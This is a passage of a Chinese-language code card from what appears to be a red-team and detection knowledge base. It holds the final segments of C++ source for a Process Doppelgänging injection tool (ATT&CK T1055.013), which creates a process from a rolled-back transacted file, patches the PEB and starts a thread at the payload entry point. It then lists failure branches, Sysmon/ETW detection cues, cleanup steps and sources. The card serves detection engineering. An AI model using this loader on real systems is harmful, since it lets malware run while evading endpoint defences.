                                       entryVa, nullptr, 0, 0, 0, 0, nullptr);  // CreateFlags/ZeroBits/StackSize/MaximumStackSize/AttributeList 全为 0 或 nullptr
    if (st != CSKF_STATUS_SUCCESS || !hThread)  // 失败按 NTSTATUS 归类，守卫会终止已创建的进程对象
        return fail(LogLevel::ERROR, "thread.create", nt_to_rc(st), nullptr,
                    "NtCreateThreadEx failed: ntstatus=0x" + hex_nt(st));
    g_state.hThread = hThread;  // 登记线程句柄供 close_all 关闭
    log_line(LogLevel::INFO, "thread.create", 0, "initial thread created at payload entry point");  // 记录首线程已在载荷入口创建

    // 17) 等待自建测试进程结束并按退出码判读；超时则终止回收。
    DWORD w = WaitForSingleObject(hProcess, static_cast<DWORD>(waitMs));  // 等待时长取命令行 --wait-ms（默认 5000 ms）
    if (w == WAIT_OBJECT_0) {  // WAIT_OBJECT_0 表示子进程已终止
        DWORD code = 0;
        if (GetExitCodeProcess(hProcess, &code) && code == 0) {  // 获取退出码成功且为 0 才算成功
            log_line(LogLevel::INFO, "process.exited", 0, "child exited: exit_code=0");  // 记录成功退出并清理全部资源
            g_state.close_all(); return 0;  // 正常收尾：关闭句柄并删除可能残留的临时文件
        }
        log_line(LogLevel::ERROR, "process.exited", 2, "child exited with nonzero status",  // GetExitCodeProcess 失败或退出码非 0 均记 ERROR 事件并返回 2
                 "E_INTERNAL: child exit_code=" + std::to_string(code));  // err 字段附 E_INTERNAL 与子进程退出码
        g_state.close_all(); return 2;  // 失败收尾后返回 2（E_INTERNAL）
    }
    TerminateProcess(hProcess, 1); WaitForSingleObject(hProcess, 5000);  // 等待超时或失败：终止自建测试进程并最多等 5 秒回收，避免残留
    log_line(LogLevel::WARN, "terminate.ok", 2, "wait failed or timed out, child terminated",  // WARN 级 terminate.ok 事件，按超时/失败选择 E_TIMEOUT 或 E_INTERNAL
             w == WAIT_TIMEOUT ? "E_TIMEOUT: wait timed out" : "E_INTERNAL: wait failed");  // 超时归 E_TIMEOUT，其他等待失败归 E_INTERNAL
    g_state.close_all(); return 2;  // 清理全部资源并返回 2
}
```
条件：见卡头前提；本段另需 `run_tx_image_chain` 已成功回滚并保留有效 `hSection`，且允许以当前进程作为父进程创建自己的测试进程。
检测/噪声：`NtCreateProcessEx` 带非空 `SectionHandle`、`NtCreateThreadEx`、远程同地址分配写入与 PEB 补丁，以及进程映像与磁盘不符（路径指向已回滚、不存在的文件，`GetMappedFileNameW` 为空）；超时会终止自建测试进程并记 `terminate.ok`。

### 9. 帮助、命令行解析与程序入口编排

本段由 `print_usage` 与新 `main` 组成：`main` 只做命令行解析与分段编排——按原始顺序解析 `--help`/`--selftest`/`--payload`/`--config`/`--log-level`/`--wait-ms`（未知参数或缺值退出 1），随后把命令行层与各输出引用交给 `merge_config_and_validate`，对 `--selftest` 或校验失败直接返回，成功则依次调用 `run_tx_image_chain` 与 `launch_and_wait` 并透传其退出码。所有配置、事务与进程逻辑均保持原调用顺序与日志事件。

```cpp
// ProcessDoppelganging.cpp 第 9/9 段：帮助、命令行解析与程序入口编排
// print_usage：向 stdout 打印用法与环境变量说明，由 --help 分支调用；无输入、无返回值，不创建事务或进程。
static void print_usage() {
    std::fputs(
        "Usage: ProcessDoppelganging.exe [--payload <PE>] [--config <JSON>] [--log-level LEVEL]\n"
        "                                [--wait-ms 100..600000] [--selftest] [--help]\n"
        "Env: CSKF_PAYLOAD_PE, CSKF_LOG_LEVEL, CSKF_CONFIG (D02 four-layer merge)\n", stdout);
}

// main：程序入口。先解析命令行，再调用 merge_config_and_validate 完成配置合并与离线自检；
// 正式运行依次调用 run_tx_image_chain 与 launch_and_wait 完成事务建节回滚、建进程与等待清理。
// --help 打印用法退出 0；配置/校验错误返回 1 或 3；运行期错误返回 2 或 4；成功返回 0。
int main(int argc, char** argv) {
    std::string cliPayload, cliLevel, cliConfig;  // 命令行层取值供四层合并使用
    bool explicitPayload = false, selftest = false, help = false;  // 显式来源、自检与帮助开关
    int waitMs = 5000;  // 等待子进程退出的默认超时 5000 ms
    // 1) 命令行解析：未知参数或缺值退出 1（E_ARG）。
    for (int i = 1; i < argc; ++i) {
        std::string arg = argv[i];
        auto need_value = [&](std::string& dst) -> bool {  // need_value lambda：取当前选项的下一个 argv 到 dst；缺值写 fatal/E_ARG 并返回 false，成功时前移 i
            if (i + 1 >= argc) { log_line(LogLevel::ERROR, "fatal", 1, "missing option value", "E_ARG: missing option value"); return false; }
            dst = argv[++i]; return true;
        };
        if (arg == "--help") { help = true; break; }  // --help 置位并跳出解析，稍后打印用法退出 0
        else if (arg == "--selftest") selftest = true;  // --selftest 仅置位，稍后只做配置/卷/PE 校验
        else if (arg == "--payload") { if (!need_value(cliPayload)) return 1; explicitPayload = true; }  // --payload 与后续 env/JSON 层共同决定 <PAYLOAD_PE> 是否显式提供
        else if (arg == "--config")  { if (!need_value(cliConfig)) return 1; }
        else if (arg == "--log-level") { if (!need_value(cliLevel)) return 1; }
        else if (arg == "--wait-ms") {  // --wait-ms 只接受纯十进制整数，范围 100..600000 ms
            std::string v; if (!need_value(v)) return 1;
            char* end = nullptr; long n = std::strtol(v.c_str(), &end, 10);  // strtol 加 end 指针校验，必须完整消费参数且无残留字符
            if (!end || *end != '\0' || n < 100 || n > 600000)
                return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "--wait-ms must be 100..600000");
            waitMs = static_cast<int>(n);
        } else return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "unknown argument");
    }

    if (help) { print_usage(); return 0; }  // --help 立即打印用法并退出 0，不校验配置也不创建事务或进程
    wchar_t tempDir[MAX_PATH] = {};  // 系统临时目录，供配置校验与事务链共享
    std::wstring payloadPath;  // 合并后的 UTF-16 载荷路径
    PayloadImage img;  // 载荷字节与入口元数据
    bool selftestDone = false;  // --selftest 短路标记
    int ec = merge_config_and_validate(cliPayload, cliLevel, cliConfig, explicitPayload, selftest,
                                       waitMs, payloadPath, img, tempDir, selftestDone);
    if (ec || selftestDone) return ec;  // 失败返回 1/3；--selftest 完成后直接返回 0
    wchar_t txPath[MAX_PATH] = {}; HANDLE hSection = nullptr;  // 事务临时路径与映像节句柄供两段共享
    ec = run_tx_image_chain(tempDir, img, hSection, txPath);
    if (ec) return ec;  // 事务写盘/建节/回滚失败，已写事件并完成清理
    return launch_and_wait(img, tempDir, hSection, txPath, waitMs);
}
```
条件：见卡头前提；本段另需控制台或 `stderr` 可写以输出帮助与日志；`--help` 优先于一切配置校验，不创建事务或进程。
检测/噪声：工具进程启动会产生 Sysmon 1/4688 记录，命令行含 `--payload`/`--config`/`--wait-ms` 等参数；`--help` 与参数错误分支不创建事务或子进程。

## 预期行为与失败分支

正常链路：`merge` 四层配置并校验（`config.loaded`）→ 临时卷本地 NTFS 检查（`fs.ntfs`）→ 读取并校验 `<PAYLOAD_PE>` 的 DOS/NT 签名、PE32+/AMD64、节表、入口与无导入约束（`pe.payload`）→ 解析 10 个 ntdll 导出（`api.resolved`）→ 生成唯一临时路径并删除占位文件（`temp.delete`）→ `CreateTransaction`（`tx.create`）→ `CreateFileTransactedW(CREATE_NEW)`（`file.transacted`）→ `NtWriteFile` 写 PE（`file.write`）→ `NtCreateSection(SEC_IMAGE)`（`section.image`）→ 关闭事务文件句柄（`file.close`）→ `NtRollbackTransaction`（`tx.rollback`）→ `NtCreateProcessEx(Section)`（`process.create`）→ 读远程 PEB 计算入口（`peb.read`）→ `RtlCreateProcessParametersEx` 构造归一化参数（`params.build`）→ 同地址写入参数与环境并更新 `PEB.ProcessParameters`（`params.copy`、`peb.update`）→ `NtCreateThreadEx(entryVa)`（`thread.create`）→ `WaitForSingleObject` + `GetExitCodeProcess`（`process.exited`）→ 守卫释放全部资源并退出 0。自备测试载荷正常退出（退出码 0）时进程退出 0；载荷返回非 0 时记 `process.exited` 并退出 2。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 命令行未知参数、缺值、`--wait-ms` 非整数或越界 | 合并阶段拒绝，不创建事务与进程 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 合并阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8、超 1 MiB 或尾随内容 | 读配置阶段拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符（应为字符串却给数字等） | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未显式提供 `<PAYLOAD_PE>`，仅靠编译期占位符默认值 | 校验阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| 路径超 260 字符、非合法 UTF-8、位于系统目录/Program Files 或为当前程序自身 | 护栏拒绝，不读 PE、不创建事务 | 1 | `E_ARG`（`fatal`） |
| 临时目录不在本地 NTFS 卷（ReFS/SMB/可移动盘等） | `fs.ntfs` 拒绝，提示 TxF 不可用 | 3 | `E_VERIFY`（`fs.ntfs`） |
| 载荷文件不存在、不可读或超过 64 MiB | 读文件阶段拒绝 | 1 | `E_NOT_FOUND`（`fatal`） |
| DOS/NT 签名错误、`e_lfanew` 越界、非 PE32+/AMD64、DLL、`SizeOfImage` 不合理、节表或入口越界 | PE 头校验拒绝 | 3 | `E_VERIFY`（`pe.payload`） |
| `<PAYLOAD_PE>` 含导入目录、延迟导入、CLR 头或 TLS 目录 | 拒绝加载并提示需提供最小无导入测试 PE | 3 | `E_VERIFY`（`pe.payload`） |
| ntdll 缺少任一所需导出 | 不创建事务与进程 | 2 | `E_INTERNAL`（`api.resolved`） |
| `GetTempFileNameW` 或删除占位文件失败 | 不创建事务 | 1、4 或 2 | `E_NOT_FOUND`/`E_PERM`/`E_INTERNAL`（`temp.delete`） |
| `CreateTransaction` 返回 `INVALID_HANDLE_VALUE` | 按 Win32 错误码判读，拒绝访问归 4 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`tx.create`） |
| `CreateFileTransactedW` 失败（含 `ERROR_TRANSACTIONS_UNSUPPORTED_REMOTE`） | 守卫回滚/关闭事务并删除临时路径 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`file.transacted`） |
| `NtWriteFile` 失败或短写 | 守卫关闭句柄、回滚事务、清理临时路径 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`file.write`） |
| `NtCreateSection(SEC_IMAGE)` 非成功（较新系统限制或 EDR/策略拦截事务文件映像） | 关闭事务文件句柄、回滚事务、清理临时路径；不回退到 delete-pending 或非事务写盘 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`section.image`） |
| `NtRollbackTransaction` 失败 | 关闭 `hSection`、回滚或关闭事务句柄、删除残留临时文件 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`tx.rollback`） |
| `NtCreateProcessEx` 失败（`STATUS_ACCESS_DENIED`、`STATUS_IMAGE_MACHINE_TYPE_MISMATCH` 等） | 关闭 `hSection` 与临时路径；无进程对象残留 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`process.create`） |
| 读 PEB、构参或同地址远程写入失败 | 守卫 `TerminateProcess` 已创建进程对象并等待回收 | 1、2 或 4 | `E_ARG`/`E_PERM`/`E_INTERNAL`（`peb.read`、`params.copy`、`peb.update`） |
| `NtCreateThreadEx` 失败 | 守卫 `TerminateProcess` 并等待回收，关闭节与临时路径 | 2 或 4 | `E_PERM`/`E_INTERNAL`（`thread.create`） |
| `WaitForSingleObject` 超时或失败 | 记 WARN，`TerminateProcess` 自建测试进程并等待回收 | 2 | `E_TIMEOUT`（超时）/`E_INTERNAL`（`terminate.ok`） |
| 子进程正常退出但退出码非 0 | 记 `process.exited` 及退出码，按失败返回 | 2 | `E_INTERNAL` |
| `--selftest` | 只校验配置、路径、NTFS 卷与 PE 头并输出样例日志行 | 0/1/3 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft Learn、Sysinternals Sysmon 说明与库内检测资料整理；本卡只做静态撰写与核对，未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命名以 `sysmon64 -s` 输出和部署配置为准，命中条件与阈值需在隔离靶场核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md) 第 3.2/3.5 节、[幽灵化与事务空洞逐段拆解](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。

- **事务 API 与 KTM 遥测（本卡最强信号）**：`KtmW32!CreateTransaction` 创建事务对象、`Kernel32!CreateFileTransactedW`（库内 [transacted_file.cpp](../../../内存与执行环境/进程注入家族/上游原文/transacted_hollowing/transacted_file.cpp) `:18`、`:23` 为上游同链路实现）在 NTFS 上创建临时文件、`NtRollbackTransaction` 撤销目录项。可观测来源包括：ETW `Microsoft-Windows-Kernel-Process`/`Microsoft-Windows-Kernel-File`（具体 TxF/KTM 事件字段与是否默认启用**写卡时回填**）、内核 KTM 回调与 NTFS minifilter 的事务日志（`IRP_MJ_CREATE` 带事务上下文、`TxF` miniversion 脏视图写、回滚记录）、以及安全审计 4656/4663（若开启对象访问审计）。普通应用极少使用 TxF，按「同一进程先建 KTM 事务、再事务性创建临时文件、随后回滚且进程映像来自未提交文件」关联可显著降低误报；Sysmon 默认事件集**不直接记录** `CreateTransaction`/`CreateFileTransacted` 参数。
- **Sysmon 事件 ID 1（ProcessCreate）与安全日志 4688 的异常表现**：本卡走 `NtCreateProcessEx` 而非 `CreateProcessW`，`Microsoft-Windows-Sysmon/Operational` 事件 1 与安全日志 4688 可能缺失、或 `Image`/`ParentImage` 与常规进程树不一致（库内 [检测映射.md](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1 节记为「4688 缺失/映像路径为空」）。本程序自身启动会产生 Sysmon 1/4688，`CommandLine` 含 `--payload`、`--config`、`--selftest`，可用 `ParentProcessId`/`ProcessGuid` 与后续子进程关联。具体在 Windows 10/11 各版本上 `NtCreateProcessEx` 是否触发事件 1 及其 `Image` 字段取值：**写卡时回填**（未在本机实测）。
- **Sysmon 事件 ID 11（FileCreate）与临时文件痕迹**：`GetTempFileNameW(L"csk")` 在 `%TEMP%` 创建唯一路径后立刻删除，事务内 `CREATE_NEW` 写入再回滚；文件时间线短且最终磁盘无文件。库内 transacted_hollowing 上游实现使用 `GetTempFileNameW(L"TH")`，故其检测映射记录 `\Windows\Temp\TH*.tmp` 类临时名；本卡前缀为 `cskf`，不可直接套用 `TH*.tmp` 规则。Sysmon 11 记录 `UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`TargetFilename`、`CreationUtcTime`、`Hashes`，可搜临时目录中「创建后迅速消失且无提交哈希」的短命文件；命中率与 minifilter 事务写可见性：**写卡时回填**。
- **进程映像与磁盘不符（核心内存判据）**：进程参数中的 `ImagePathName` 指向已回滚、磁盘上不存在的临时路径；`QueryFullProcessImageNameW`/`GetProcessImageFileNameW` 与该路径对应，但对路径取文件哈希或打开读取失败；主模块由 `SEC_IMAGE` 节映射，内存类型为 `MEM_IMAGE`（非 `MEM_PRIVATE`、无 RWX 节），节权限保持原 PE 的权限，且 `GetMappedFileNameW` 可能为空或指向已消失的临时名；磁盘上找不到与内存中 DOS/NT 头、节内容、入口点一致的可打开文件。`Sysmon` 事件 25（ProcessTampering，`Type` 含 `Image is replaced`/`Image is locked`/`File is locked` 等）针对 hollowing/herpaderping 更为常见，本卡不走 `NtUnmapViewOfSection` 或磁盘覆写，事件 25 是否触发**写卡时回填**；Sysmon 官方事件说明见 [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)。
- **Sysmon 事件 ID 7（ImageLoad）、8（CreateRemoteThread）、10（ProcessAccess）**：本卡以 `NtCreateThreadEx` 在**自建新进程**内创建首线程，正常路径不调用 `CreateRemoteThread`、不对既存进程 `OpenProcess`，故事件 8 与跨进程事件 10 不应出现；若出现，应排查其他注入行为。事件 7 记录 `ImageLoaded`、`Hashes`、`Signed`、`SignatureStatus`，本卡主模块来自事务节，通常无对应磁盘映像加载事件，模块列表与入口代码缺少可核对的已签名文件。
- **ETW-TI 与内核回调**：具备 `Microsoft-Windows-Threat-Intelligence` 专用消费者或内核回调能力的 EDR 可观测 `NtCreateSection`（`AllocationAttributes` 含 `SEC_IMAGE`、文件句柄为事务文件）、`NtCreateProcessEx`（`SectionHandle` 非空）、`NtCreateThreadEx` 与 `NtRollbackTransaction`；普通 Sysmon/ETW 会话收不到 ETW-TI（库内 [检测映射.md](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1、5 节）。ETW-TI 中各事件的字段枚举与 `SEC_IMAGE` 参数可见性：**写卡时回填**。
- **ATT&CK 回填**：`T1055.013`（Process Injection: Process Doppelgänging，父技术 `T1055` Process Injection，战术 Defense Evasion/TA0005 与 Privilege Escalation/TA0004；库内 [T1055.html](../../../../参考资料/引用原文/公开文章与工具选编/MITRE-ATTACK/原始HTML/T1055.html) 的 `T1055` 子技术表与 [官方页](https://attack.mitre.org/techniques/T1055/013/)）。与同族 `T1055.012`（Process Hollowing）、`T1055.015`（Process Ghosting）按「事务写盘 vs 挂起替换 vs delete-pending」区分；库内 [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 收录 `T1055.012` 的 Atomic Red Team 静态对照，不含 `T1055.013` 原子测试。SIGMA/具体检测规则命中阈值、KTM 事务遥测字段与 Sysmon 1/11/25 在本卡调用链上的实际触发条件：**写卡时回填**（未在本机实测）。

## 清理与回滚

- 程序内回滚与清理：任何失败路径都调用 `g_state.close_all()`，按「线程 → 进程 → 节 → 事务文件 → 事务」顺序关闭句柄；若回滚尚未成功，事务最后一个句柄关闭时由 KTM 自动回滚；`params` 调 `RtlDestroyProcessParameters`、环境块调 `DestroyEnvironmentBlock`，并检查 `txPath` 是否残留 0 字节文件，存在则 `DeleteFileW`。在 `NtCreateProcessEx` 成功而 `NtCreateThreadEx` 失败，或等待超时/子进程未正常退出时，调用 `TerminateProcess(hProcess, 1)` + `WaitForSingleObject(hProcess, 5000)` 回收本卡创建的进程对象。编译产生的可执行文件不提交入库。
- 手工复核与结束残留进程：若工具被强行终止，事务由 KTM 在句柄关闭时自动回滚，残留的自建测试子进程按 PID 结束，例如 `taskkill /PID 1234 /F` 或 PowerShell `Stop-Process -Id 1234 -Force`（示例数字换成实际 PID）；不要按映像名批量结束系统进程。检查 `%TEMP%\csk*.tmp` 是否有本卡残留占位文件并逐一确认后删除。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与日志：删除隔离靶场中的自备 `<PAYLOAD_PE>`、编译产物 `ProcessDoppelganging.exe` 与 `.obj`、临时配置 `cskf.json`、重定向的 `stderr` 日志与自检脚本；核对工作目录与仓库中只保留本卡 Markdown，没有二进制、PE 样本、日志与脚本。
- 清理环境变量与配置：PowerShell `Remove-Item Env:CSKF_PAYLOAD_PE, Env:CSKF_LOG_LEVEL, Env:CSKF_CONFIG`（或逐个 `Remove-Item Env:CSKF_*`），Bash `unset CSKF_PAYLOAD_PE CSKF_LOG_LEVEL CSKF_CONFIG`，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集 TxF/KTM 或 Sysmon 事件临时安装 minifilter、启用审计策略或调整 Sysmon 配置，用备份配置或 `auditpol /restore` 恢复，并 `sysmon64 -c` 重新加载测试前配置，删除采集到的 evtx 副本与临时日志，复核配置与测试前一致、无本卡工具与测试子进程残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-22 需求行、调用链与检测观测要求；本次只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-22 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[幽灵化与事务空洞逐段拆解](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)：Doppelgänging 机制、ETW-TI 可见性边界、内存-磁盘一致性验证。
- [transacted_hollowing/README.md](../../../内存与执行环境/进程注入家族/上游原文/transacted_hollowing/README.md)、[transacted_file.cpp](../../../内存与执行环境/进程注入家族/上游原文/transacted_hollowing/transacted_file.cpp)：TxF 事务建立映像节与回滚后节仍有效的上游实现。
- [process_ghosting/main.cpp](../../../内存与执行环境/进程注入家族/上游原文/process_ghosting/main.cpp)、[herpaderping/README.md](../../../内存与执行环境/进程注入家族/上游原文/herpaderping/README.md)：`NtCreateProcessEx`/参数构造与同族差别对照。
- [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md)：4688 与 Sysmon 1/7/10/11/25 分工。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[T1055.html](../../../../参考资料/引用原文/公开文章与工具选编/MITRE-ATTACK/原始HTML/T1055.html)：`T1055` 子技术表与 `T1055.012` 静态对照。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | 标题与发布者 | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- | --- |
| Microsoft Learn | Transactional NTFS (TxF)（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/fileio/transactional-ntfs-portal> | 文档页 2026-12-22 核对 | TxF 自 Windows Vista 起提供、基于 KTM、未来 Windows 版本可能不可用 |
| Microsoft Learn | Alternatives to using Transactional NTFS（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/fileio/deprecation-of-txf> | 文档页 2026-12-22 核对 | Microsoft 建议在将来可能弃用 TxF 的前提下改用替代方案 |
| Microsoft Learn | CreateTransaction function (ktmw32.h)（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/ktmw32/nf-ktmw32-createtransaction> | 文档页 2026-12-22 核对 | `CreateOptions`/`IsolationLevel`/`IsolationFlags` 为 0、失败返回 `INVALID_HANDLE_VALUE`、关闭最后句柄触发回滚 |
| Microsoft Learn | CreateFileTransactedW function (winbase.h)（Microsoft） | <https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createfiletransacteda> | 文档页 2026-12-22 核对 | 仅本地对象、SMB 3.0 与 ReFS/CSVFS 不支持、`hTransaction` 语义、提交/回滚前须关闭句柄 |
| Microsoft Learn | Sysmon events / Sysmon（Microsoft Sysinternals） | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | v15.31（2026-12-15 页面版本） | 事件 1/7/8/10/11/25 语义与 Schema |
| MITRE ATT&CK | Process Injection: Process Doppelgänging, T1055.013（The MITRE Corporation） | <https://attack.mitre.org/techniques/T1055/013/> | 在线条目（2026-12-22 核对） | `T1055.013` 编号、父技术 `T1055` 与战术归属 |
| GitHub（库内上游原文） | transacted_hollowing（hasherezade） | <https://github.com/hasherezade/transacted_hollowing> | 提交 `d180e247c9870787979ea7104beb97cfd568e051`（库内拆解注释记录） | `transacted_file.cpp` 事务建节与回滚链路 |
| GitHub（库内上游原文） | process_ghosting（hasherezade） | <https://github.com/hasherezade/process_ghosting> | 提交 `1b2c607902d0c98380469741f9d34b9001e7bea1`（库内拆解注释记录） | `NtCreateProcessEx` 与参数构造对照 |
| GitHub（库内上游原文） | Process Herpaderping（Johnny Shaw） | <https://github.com/johnnyshaw/ProcessHerpaderping> | 写卡时回填 | `transact -> write -> map -> rollback -> execute` 与 Herpaderping 差别对照 |

未在官方文档中取得稳定结论或未在本机实测的事项：`NtCreateProcessEx` 在 Windows 10/11 各版本上触发 Sysmon 1/4688 与事件 25 的实际条件、TxF/KTM 事务遥测在 ETW `Microsoft-Windows-Kernel-File` 中的事件与字段、minifilter 对事务脏视图写的可见性与临时文件规则命中率、归一化参数同地址写入在不同内存布局下的成功率、无 CRT/SEH 初始化路径对自备测试 PE 的限制、较新系统与 EDR 策略对 `NtCreateSection(SEC_IMAGE)` 事务文件的拦截码分布、事件 10 的实际 `GrantedAccess` 与 `CallTrace`，均留待隔离靶场回填；本卡证据状态为「文档核对」，不写成靶场实测。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、事件编号、API 名称、Windows SDK/MSVC 版本号、MITRE ATT&CK 编号、上游仓库与 URL 归各自发布方所有，仅作出处标注与事实核对；第三方文档与源码的完整内容和使用条款以对应许可与 URL 为准。文中不包含真实地址、令牌、凭据、密钥、主机名与真实恶意 PE，示例路径、基址、PID 与日志时间戳均为虚构。

取得日期：2026-12-22。
